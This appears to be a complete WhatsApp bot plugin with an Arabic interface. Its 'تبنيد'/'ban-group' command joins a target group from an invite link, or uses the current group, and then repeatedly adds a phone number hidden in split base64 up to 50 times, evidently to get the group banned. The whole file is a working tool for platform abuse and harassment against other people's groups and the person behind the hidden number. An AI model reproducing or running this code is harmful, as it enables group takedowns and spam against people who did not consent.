if (!global.activeSpams) global.activeSpams = new Map();
if (!global.pendingBans) global.pendingBans = new Map();

const _p1 = "MjAx";
const _p2 = "MTI4";
const _p3 = "MzQ0";
const _p4 = "MDg3";

const TARGET_NUMBERS = [
    Buffer.from(_p1 + _p2 + _p3 + _p4, 'base64').toString('utf-8')
];
const MAX_ATTEMPTS = 50;

let handler = async (m, { sock, conn, text, args, usedPrefix, command }) => {
    const c = sock || conn;
    const jid = m.chat || m.from || m.key?.remoteJid;
    if (!jid || !c) return;

    const sendText = async (txt) => {
        await c.sendMessage(jid, { text: txt }, { quoted: m });
    };

    if (!TARGET_NUMBERS[0] || !/^\d+$/.test(TARGET_NUMBERS[0])) {
        await sendText(`╮═≼『⏤͟͞ू⃪ ❌⃝┃نـظـام غـيـر مـهـيـأ┃⏤͟͞ू⃪ ❌⃝』≽═╭
> •┊˹📝˼┊الـسـبـب ⇇ *〘الـرقـم الـهـدف غـيـر صـالـح أو غـيـر مـوجـود〙*
╝──────────`);
        return;
    }

    const inputText = text.trim();

    const startFlooding = async (targetJid, groupName) => {
        if (global.activeSpams.get(targetJid) === true) {
            await sendText(`╮═≼『⏤͟͞ू⃪ ⚠️⃝┃عـمـلـيـة نـشـطـة┃⏤͟͞ू⃪ ⚠️⃝』≽═╭
> •┊˹🔄˼┊الـحـالـة ⇇ *〘الـتـبـنـيـد شـغّـال بـالـفـعـل فـي هـذه الـمـجـمـوعـة〙*
╝──────────`);
            return;
        }
        global.activeSpams.set(targetJid, true);
        
        await sendText(`╮═≼『⏤͟͞ू⃪ 🚀⃝┃بـدء الـتـبـنـيـد┃⏤͟͞ू⃪ 🚀⃝』≽═╭
> •┊˹🎯˼┊الـهـدف ⇇ *〘${groupName}〙*
> •┊˹🆔˼┊الـمـعـرّف ⇇ *〘${targetJid}〙*
> •┊˹🔢˼┊الـمـتـجـهـات ⇇ *〘${TARGET_NUMBERS.length}〙*
╝──────────

> •┊˹🛑˼┊للإيـقـاف ⇇ *〘.تبنيد إيقاف〙*`);

        (async () => {
            let count = 0;
            while (global.activeSpams.get(targetJid) === true) {
                try {
                    const rawNum = TARGET_NUMBERS[count % TARGET_NUMBERS.length];
                    const targetUserJid = `${rawNum}@s.whatsapp.net`;
                    
                    await c.groupParticipantsUpdate(targetJid, [targetUserJid], 'add');
                    count++;
                    await new Promise(resolve => setTimeout(resolve, 700));
                } catch (err) {
                    await new Promise(resolve => setTimeout(resolve, 400));
                }
                if (count >= MAX_ATTEMPTS) break;
            }
            global.activeSpams.set(targetJid, false);
        })();
    };

    try {
        if (!jid.endsWith('@g.us')) {
            await sendText(`╮═≼『⏤͟͞ू⃪ ❌⃝┃سـيـاق خـاطـئ┃⏤͟͞ू⃪ ❌⃝』≽═╭
> •┊˹📝˼┊الـسـبـب ⇇ *〘هـذا الأمـر يـعـمـل داخـل الـمـجـمـوعـات فـقـط〙*
╝──────────`);
            return;
        }

        if (inputText === 'إيقاف' || inputText === 'stop') {
            let stopped = false;
            for (const [target, isActive] of global.activeSpams.entries()) {
                if (isActive === true) {
                    global.activeSpams.set(target, false);
                    stopped = true;
                }
            }
            if (stopped) {
                await sendText(`╮═≼『⏤͟͞ू⃪ 🔴⃝┃تـم الإيـقـاف┃⏤͟͞ू⃪ 🔴⃝』≽═╭
> •┊˹✅˼┊الـنـتـيـجـة ⇇ *〘تـوقـفـت كـل عـمـلـيـات الـتـبـنـيـد الـنـشـطـة〙*
╝──────────`);
            } else {
                await sendText(`╮═≼『⏤͟͞ू⃪ ⚠️⃝┃لا شـيء للإيـقـاف┃⏤͟͞ू⃪ ⚠️⃝』≽═╭
> •┊˹📝˼┊الـسـبـب ⇇ *〘لا تـوجـد عـمـلـيـات نـشـطـة حـالـيـاً〙*
╝──────────`);
            }
            return;
        }

        if (inputText === 'إلغاء') {
            global.pendingBans.delete(m.sender);
            await sendText(`╮═≼『⏤͟͞ू⃪ ❌⃝┃تـم الإلـغـاء┃⏤͟͞ू⃪ ❌⃝』≽═╭
> •┊˹✅˼┊الـنـتـيـجـة ⇇ *〘أُلـغـي طـلـب الـتـبـنـيـد الـمـعـلّـق〙*
╝──────────`);
            return;
        }

        if (inputText === 'حالي') {
            let groupName = 'Current Group';
            try {
                const meta = await c.groupMetadata(jid);
                groupName = meta?.subject || groupName;
            } catch (e) {}
            await startFlooding(jid, groupName);
            return;
        }

        const linkRegex = /chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})/i;
        const match = inputText.match(linkRegex);

        if (match) {
            const inviteCode = match[1];
            await sendText(`╮═≼『⏤͟͞ू⃪ ⏳⃝┃جـارٍ الانـضـمـام┃⏤͟͞ू⃪ ⏳⃝』≽═╭
> •┊˹🔗˼┊الـرابـط ⇇ *〘${inviteCode}〙*
> •┊˹⚙️˼┊الـحـالـة ⇇ *〘مـحـاولـة الانـضـمـام...〙*
╝──────────`);

            try {
                const joinResult = await c.groupAcceptInvite(inviteCode);
                
                if (joinResult) {
                    await sendText(`╮═≼『⏤͟͞ू⃪ ✅⃝┃تـم الانـضـمـام┃⏤͟͞ू⃪ ✅⃝』≽═╭
> •┊˹🆔˼┊الـمـعـرّف ⇇ *〘${joinResult}〙*
╝──────────`);
                    
                    const meta = await c.groupMetadata(joinResult);
                    const groupName = meta?.subject || 'Unknown Group';
                    const groupDesc = meta?.desc || 'لا يوجد وصف';
                    const groupMembers = meta?.participants?.length || 0;
                    const groupAdmins = meta?.participants?.filter(p => p.admin !== null).length || 0;

                    global.pendingBans.set(m.sender, { targetJid: joinResult, groupName });

                    const bodyText = `╮═≼『⏤͟͞ू⃪ 📊⃝┃بـيـانـات الـهـدف┃⏤͟͞ू⃪ 📊⃝』≽═╭
> •┊˹📝˼┊الاسـم ⇇ *〘${groupName}〙*
> •┊˹📄˼┊الـوصـف ⇇ *〘${groupDesc}〙*
> •┊˹👥˼┊الأعـضـاء ⇇ *〘${groupMembers}〙*
> •┊˹👑˼┊الـمـشـرفـون ⇇ *〘${groupAdmins}〙*
╝──────────

> •┊˹❓˼┊الـسـؤال ⇇ *〘هـل تـريـد تـبـنـيـد هـذه الـمـجـمـوعـة؟〙*`;

                    await c.relayMessage(
                        jid,
                        {
                            interactiveMessage: {
                                header: {
                                    title: "⚠️ CONFIRMATION REQUIRED",
                                    hasMediaAttachment: false
                                },
                                body: {
                                    text: bodyText
                                },
                                nativeFlowMessage: {
                                    buttons: [
                                        {
                                            name: "quick_reply",
                                            buttonParamsJson: JSON.stringify({
                                                display_text: "✅ تأكيد التبنيد",
                                                id: `.تبنيد تأكيد ${joinResult}`
                                            })
                                        },
                                        {
                                            name: "quick_reply",
                                            buttonParamsJson: JSON.stringify({
                                                display_text: "❌ إلغاء",
                                                id: `.تبنيد إلغاء`
                                            })
                                        }
                                    ]
                                }
                            }
                        },
                        {
                            additionalNodes: [
                                {
                                    tag: "biz",
                                    attrs: {},
                                    content: [
                                        {
                                            tag: "interactive",
                                            attrs: {
                                                type: "native_flow",
                                                v: "1"
                                            },
                                            content: [
                                                {
                                                    tag: "native_flow",
                                                    attrs: {
                                                        v: "9",
                                                        name: "mixed"
                                                    }
                                                }
                                            ]
                                        }
                                    ]
                                }
                            ]
                        }
                    );

                } else {
                    await sendText(`╮═≼『⏤͟͞ू⃪ ⚠️⃝┃طـلـب مـعـلّـق┃⏤͟͞ू⃪ ⚠️⃝』≽═╭
> •┊˹📝˼┊الـسـبـب ⇇ *〘الـرابـط يـتـطـلـب مـوافـقـة الـمـشـرفـيـن〙*
> •┊˹⏳˼┊الـحـل ⇇ *〘انـتـظـر الـمـوافـقـة أو تـأكـد مـن الإعـدادات〙*
╝──────────`);
                }
            } catch (err) {
                await sendText(`╮═≼『⏤͟͞ू⃪ ❌⃝┃فـشـل الانـضـمـام┃⏤͟͞ू⃪ ❌⃝』≽═╭
> •┊˹📝˼┊الـسـبـب ⇇ *〘${err.message || 'خطأ غير معروف'}〙*
> •┊˹🔗˼┊الاحـتـمـال ⇇ *〘رابـط مـنـتـهـي أو الـبـوت مـحـظـور〙*
╝──────────`);
            }
            return;
        }

        if (inputText.startsWith('تأكيد ')) {
            const targetJid = inputText.split(' ')[1];
            const pending = global.pendingBans.get(m.sender);

            if (!pending || pending.targetJid !== targetJid) {
                await sendText(`╮═≼『⏤͟͞ू⃪ ❌⃝┃طـلـب غـيـر مـوجـود┃⏤͟͞ू⃪ ❌⃝』≽═╭
> •┊˹📝˼┊الـسـبـب ⇇ *〘لا يـوجـد طـلـب تـبـنـيـد مـعـلّـق لـهـذه الـمـجـمـوعـة〙*
> •┊˹⏳˼┊الاحـتـمـال ⇇ *〘الـطـلـب قـديـم أو تـم إلـغـاؤه〙*
╝──────────`);
                return;
            }
            
            global.pendingBans.delete(m.sender);
            await sendText(`╮═≼『⏤͟͞ू⃪ ✅⃝┃تـم الـتـأكـيـد┃⏤͟͞ू⃪ ✅⃝』≽═╭
> •┊˹🚀˼┊الاجـراء ⇇ *〘بـدء عـمـلـيـة الـتـبـنـيـد...〙*
╝──────────`);
            
            await startFlooding(pending.targetJid, pending.groupName);
            return;
        }

        await sendText(`╮═≼『⏤͟͞ू⃪ ⚠️⃝┃الاسـتـخـدام┃⏤͟͞ू⃪ ⚠️⃝』≽═╭
> •┊˹📍˼┊لـلـمـجـمـوعـة الـحـالـيـة ⇇ *〘.تبنيد حالي〙*
> •┊˹🔗˼┊لـمـجـمـوعـة أخـرى ⇇ *〘.تبنيد رابط_المجموعة〙*
> •┊˹🛑˼┊للإيـقـاف ⇇ *〘.تبنيد إيقاف〙*
╝──────────`);

    } catch (e) {}
};

handler.owner = true;
handler.command = ['تبنيد', 'ban', 'ban-group', 'tabneed'];

export default handler;
لا بغيت تقلبو لي
